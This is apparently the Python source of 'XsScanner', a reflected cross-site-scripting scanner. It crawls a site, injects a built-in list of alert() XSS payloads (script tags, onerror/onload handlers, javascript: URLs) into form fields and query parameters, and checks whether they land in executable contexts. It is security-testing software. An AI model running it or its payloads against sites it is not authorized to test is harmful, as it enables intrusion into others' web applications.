#!/usr/bin/env python3
"""XsScanner: finds reflected XSS in HTML forms and URL parameters.

For every injectable form field and query parameter it submits payloads one
at a time and checks the response. A finding is "confirmed" when the payload
lands in an executable spot (an event handler, a <script> block or a
javascript: URL) and "reflected" when it comes back unescaped but the
context could not be confirmed.

Only test applications you own or are authorized to test.
"""
import argparse
import html
import json
import os
import random
import re
import sys
import time
from collections import deque
from urllib.parse import parse_qsl, urldefrag, urlencode, urljoin, urlparse, urlunparse

import requests
from bs4 import BeautifulSoup

__version__ = "2.0.0"

# the PortSwigger cheat sheet list, shipped with the package; --payloads full selects it
FULL_PAYLOADS = os.path.join(os.path.dirname(os.path.abspath(__file__)), "payloads.txt")

# {m} is replaced by a random marker so a hit can be traced back to its payload.
QUICK_PAYLOADS = [
    "<script>alert({m})</script>",
    "<img src=x onerror=alert({m})>",
    "\"><svg onload=alert({m})>",
    "'><img src=x onerror=alert({m})>",
    "\" autofocus onfocus=alert({m}) x=\"",
    "' autofocus onfocus=alert({m}) x='",
    "</textarea><script>alert({m})</script>",
    "</title><script>alert({m})</script>",
    "<details open ontoggle=alert({m})>",
    "';alert({m})//",
    "\";alert({m})//",
    "javascript:alert({m})",
]

SKIP_INPUT_TYPES = {"submit", "button", "image", "reset", "file", "checkbox", "radio", "password"}
URL_ATTRS = ("href", "src", "action", "formaction", "data")

# Responses a browser renders as a document; anything else (JSON, plain text) never runs a payload.
RENDERED_TYPES = {"", "text/html", "application/xhtml+xml", "image/svg+xml", "text/xml", "application/xml"}

# Comments and script/style blocks are kept whole; inside textarea, title and the like, a browser
# reads markup as plain text, which html.parser does not know, so their content is escaped first.
_RAW_TEXT = re.compile(
    r"<!--.*?(?:-->|\Z)"
    r"|<(script|style)\b.*?(?:</\1(?:[\s/][^>]*)?>|\Z)"
    r"|<(textarea|title|xmp|iframe|noembed|noframes|noscript)\b([^>]*)>(.*?)(</\2(?:[\s/][^>]*)?>|\Z)",
    re.I | re.S)
_SCRIPT_BODY = re.compile(r"<script\b[^>]*>(.*?)(?:</script(?:[\s/][^>]*)?>|\Z)", re.I | re.S)


def load_payloads(path):
    if path == "full":
        path = FULL_PAYLOADS
    with open(path, encoding="utf-8") as fh:
        return [l.rstrip("\n") for l in fh if l.strip() and not l.startswith("#")]


def js_state(code, index):
    """What code[index] sits in: None for real JavaScript, else the open quote, '//' or '/*'."""
    quote, i = None, 0
    while i < index:
        c = code[i]
        if quote in ("//", "/*"):
            if quote == "//" and c == "\n":
                quote = None
            elif quote == "/*" and code.startswith("*/", i):
                quote, i = None, i + 1
        elif quote:
            if c == "\\":
                i += 1
            elif c == quote:
                quote = None
        elif c in "'\"`":
            quote = c
        elif code.startswith("//", i) or code.startswith("/*", i):
            quote, i = code[i:i + 2], i + 1
        i += 1
    return quote


def outside_js_string(code, index):
    """True when code[index] is real JavaScript, not inside a string, template or comment."""
    return js_state(code, index) is None


def as_browser_sees(html_text):
    """The page with textarea/title-style content escaped, so the parser agrees with a browser."""
    def escape_raw(m):
        if not m.group(2):
            return m.group(0)
        return f"<{m.group(2)}{m.group(3)}>{html.escape(m.group(4), quote=False)}{m.group(5)}"
    return _RAW_TEXT.sub(escape_raw, html_text)


def fires_unprompted(tag, attr):
    """True when a browser runs this event handler by itself, with no click, hover or keypress."""
    name = tag.name.lower()
    if attr in ("onfocus", "onfocusin"):
        return tag.has_attr("autofocus")
    if attr == "onload":
        return name in ("body", "svg", "iframe", "frameset", "style")
    if attr == "onpageshow":
        return name == "body"
    if attr == "onerror":
        if name == "input":
            return str(tag.get("type", "")).lower() == "image" and tag.has_attr("src")
        return name in ("img", "video", "audio", "source", "script") and tag.has_attr("src")
    if attr == "ontoggle":
        return name == "details" and tag.has_attr("open")
    if attr in ("onbegin", "onend"):
        return name in ("animate", "set", "animatetransform", "animatemotion")
    return False


def renders_as_html(content_type):
    return content_type.split(";")[0].strip().lower() in RENDERED_TYPES


def confirm_execution(html_text, marker, payload=""):
    """Return evidence if the marker ended up somewhere a browser would run it."""
    if not marker:
        return None
    needle = f"alert({marker})"
    soup = BeautifulSoup(as_browser_sees(html_text), "html.parser")
    for tag in soup.find_all(True):
        for attr, value in tag.attrs.items():
            value = " ".join(value) if isinstance(value, list) else str(value)
            if attr.lower().startswith("on") and needle in value and fires_unprompted(tag, attr.lower()):
                return f"<{tag.name} {attr}=...> event handler"
            if attr.lower() in URL_ATTRS and value.strip().lower().startswith("javascript:") and needle in value:
                return f"<{tag.name} {attr}=javascript:...> URL"
        # In a script block the payload must come back unchanged, and the call must sit
        # where a statement or expression can start; otherwise the script is a syntax error.
        if tag.name == "script" and tag.string and needle in tag.string and payload in html_text:
            code = tag.string
            start = code.find(needle)
            while start != -1:
                before = code[:start].rstrip()
                if outside_js_string(code, start) and (not before or before[-1] in ";{}(,+-*/|&!?:"):
                    return "<script> block, outside any string"
                start = code.find(needle, start + 1)
    return None


def escapes_nothing(html_text, payload, start):
    """True when this copy of the payload sits inside a JavaScript string it cannot close."""
    for m in _SCRIPT_BODY.finditer(html_text):
        if m.start(1) <= start < m.end(1):
            quote = js_state(m.group(1), start - m.start(1))
            return (quote in ("'", '"', "`") and quote not in payload and "\\" not in payload
                    and "</script" not in payload.lower() and not (quote == "`" and "${" in payload))
    return False


def reflected_raw(payload, html_text):
    """The payload came back verbatim somewhere other than a JavaScript string it cannot leave."""
    start = html_text.find(payload)
    while start != -1:
        if not escapes_nothing(html_text, payload, start):
            return True
        start = html_text.find(payload, start + 1)
    return False


def meaningful_reflection(payload, html_text):
    """An unescaped echo only matters if the payload carries HTML or JS syntax characters."""
    return any(c in payload for c in "<>\"'") and reflected_raw(payload, html_text)


class Scanner:
    def __init__(self, args):
        self.args = args
        self.session = requests.Session()
        self.session.headers["User-Agent"] = f"XsScanner/{__version__} (+https://github.com/Wh1teHatUn1c0rn/XsScanner)"
        self.requests_made = 0
        self.findings = []
        if args.payloads:
            self.payloads = [(p, None) for p in load_payloads(args.payloads)]
        else:
            self.payloads = []
            for p in QUICK_PAYLOADS:
                marker = str(random.randint(100000, 999999))
                self.payloads.append((p.replace("{m}", marker), marker))

    def request(self, method, url, data=None):
        if self.args.delay:
            time.sleep(self.args.delay)
        self.requests_made += 1
        try:
            if method == "post":
                return self.session.post(url, data=data, timeout=self.args.timeout, allow_redirects=True)
            return self.session.get(url, params=data, timeout=self.args.timeout, allow_redirects=True)
        except requests.RequestException as e:
            print(f"  [!] {method.upper()} {url}: {e}")
            return None

    # ------------------------------------------------------------ discovery

    def crawl(self, start):
        """Same-host breadth-first crawl; returns {url: html}."""
        host = urlparse(start).netloc
        queue, seen, pages = deque([start]), {start}, {}
        while queue and len(pages) < self.args.crawl:
            url = queue.popleft()
            resp = self.request("get", url)
            if resp is None or "html" not in resp.headers.get("Content-Type", ""):
                continue
            pages[url] = resp.text
            for a in BeautifulSoup(resp.text, "html.parser").find_all("a", href=True):
                link = urldefrag(urljoin(url, a["href"]))[0]
                if urlparse(link).scheme in ("http", "https") and urlparse(link).netloc == host and link not in seen:
                    seen.add(link)
                    queue.append(link)
        return pages

    @staticmethod
    def forms_on(page_url, html_text):
        forms = []
        for form in BeautifulSoup(html_text, "html.parser").find_all("form"):
            action = urljoin(page_url, form.get("action") or page_url)
            method = (form.get("method") or "get").lower()
            fields, injectable = {}, []
            for el in form.find_all(["input", "textarea", "select"]):
                name = el.get("name")
                if not name:
                    continue
                kind = (el.get("type") or "text").lower() if el.name == "input" else el.name
                if el.name == "select":
                    option = el.find("option")
                    fields[name] = option.get("value", option.text) if option else ""
                elif el.name == "textarea":
                    fields[name] = el.text or "test"
                else:
                    fields[name] = el.get("value") or "test"
                if kind not in SKIP_INPUT_TYPES and el.name != "select":
                    injectable.append(name)
            if injectable:
                forms.append({"action": action, "method": "post" if method == "post" else "get",
                              "fields": fields, "injectable": injectable, "page": page_url})
        return forms

    # ------------------------------------------------------------ testing

    @staticmethod
    def verdict(resp, payload, marker):
        """(status, evidence) for one response, or None when the payload did nothing."""
        if resp is None or not renders_as_html(resp.headers.get("Content-Type", "")):
            return None
        evidence = confirm_execution(resp.text, marker, payload)
        if evidence:
            return "confirmed", evidence
        if (marker is None and meaningful_reflection(payload, resp.text)) \
                or (marker and "<" in payload and reflected_raw(payload, resp.text)):
            return "reflected", "payload reflected unescaped; check the context by hand"
        return None

    def report(self, finding, resp=None):
        """Record a finding. resp is the response behind it, for subclasses that keep evidence."""
        self.findings.append(finding)
        label = "CONFIRMED" if finding["status"] == "confirmed" else "reflected"
        print(f"  [+] {label}: {finding['method'].upper()} {finding['url']} param={finding['param']} "
              f"payload={finding['payload'][:70]}")

    def try_payloads(self, send, where):
        """Send each payload. Without --all, stop at the first confirmed hit; a merely reflected
        one is kept back while traceable payloads remain, since a later one may confirm it."""
        held = None
        for payload, marker in self.payloads:
            resp = send(payload)
            result = self.verdict(resp, payload, marker)
            if not result:
                continue
            finding = dict(where, payload=payload, status=result[0], evidence=result[1])
            if self.args.all:
                self.report(finding, resp)
            elif result[0] == "confirmed" or marker is None:
                return self.report(finding, resp)
            elif held is None:
                held = (finding, resp)
        if held:
            self.report(*held)

    def test_form(self, form):
        for field in form["injectable"]:
            where = {"url": form["action"], "method": form["method"], "param": field, "found_on": form["page"]}
            self.try_payloads(lambda p: self.request(form["method"], form["action"], dict(form["fields"], **{field: p})),
                              where)

    def test_params(self, url):
        parts = urlparse(url)
        params = parse_qsl(parts.query, keep_blank_values=True)
        base = urlunparse(parts._replace(query=""))
        for i, (name, _) in enumerate(params):
            def send(payload):
                trial = list(params)
                trial[i] = (name, payload)
                return self.request("get", base + "?" + urlencode(trial))
            self.try_payloads(send, {"url": base, "method": "get", "param": name, "found_on": url})

    def run(self, start):
        pages = self.crawl(start)
        forms = [f for url, text in pages.items() for f in self.forms_on(url, text)]
        param_urls = sorted({u for u in pages if urlparse(u).query} | ({start} if urlparse(start).query else set()))
        print(f"[*] {len(pages)} page(s), {len(forms)} form(s) with injectable fields, "
              f"{len(param_urls)} URL(s) with parameters, {len(self.payloads)} payload(s)")
        for form in forms:
            print(f"[*] Form {form['method'].upper()} {form['action']} fields={form['injectable']}")
            self.test_form(form)
        for url in param_urls:
            print(f"[*] Parameters of {url}")
            self.test_params(url)


def main(argv=None):
    parser = argparse.ArgumentParser(prog="xsscanner",
                                     description="XsScanner: reflected XSS scanner for forms and URL parameters. "
                                                 "Only test applications you are authorized to test.")
    parser.add_argument("--version", action="version", version=f"XsScanner {__version__}")
    parser.add_argument("url", help="start URL, e.g. https://target.example/search?q=test")
    parser.add_argument("--crawl", type=int, default=1, help="same-site pages to visit for forms and parameters (default 1)")
    parser.add_argument("--payloads", help="'full' for the bundled 421-payload PortSwigger list, or a file with one payload per line; "
                                           "default is a quick built-in set with traceable markers")
    parser.add_argument("--all", action="store_true", help="keep testing a parameter after its first hit")
    parser.add_argument("--delay", type=float, default=0.0, help="seconds to wait between requests")
    parser.add_argument("--timeout", type=float, default=10.0, help="request timeout in seconds (default 10)")
    parser.add_argument("-o", "--output", help="write findings to a JSON file")
    args = parser.parse_args(argv)

    if urlparse(args.url).scheme not in ("http", "https"):
        parser.error("the URL must start with http:// or https://")

    scanner = Scanner(args)
    try:
        scanner.run(args.url)
    except KeyboardInterrupt:
        print("\n[!] Interrupted.")

    confirmed = sum(1 for f in scanner.findings if f["status"] == "confirmed")
    print(f"[*] {scanner.requests_made} requests, {len(scanner.findings)} finding(s), {confirmed} confirmed")
    if not scanner.findings:
        print("[*] No reflected XSS found. Stored and DOM-based XSS are out of scope for this tool.")
    if args.output:
        with open(args.output, "w", encoding="utf-8") as fh:
            json.dump(scanner.findings, fh, indent=2)
        print(f"[*] Findings saved to {args.output}")
    return 1 if scanner.findings else 0


if __name__ == "__main__":
    sys.exit(main())
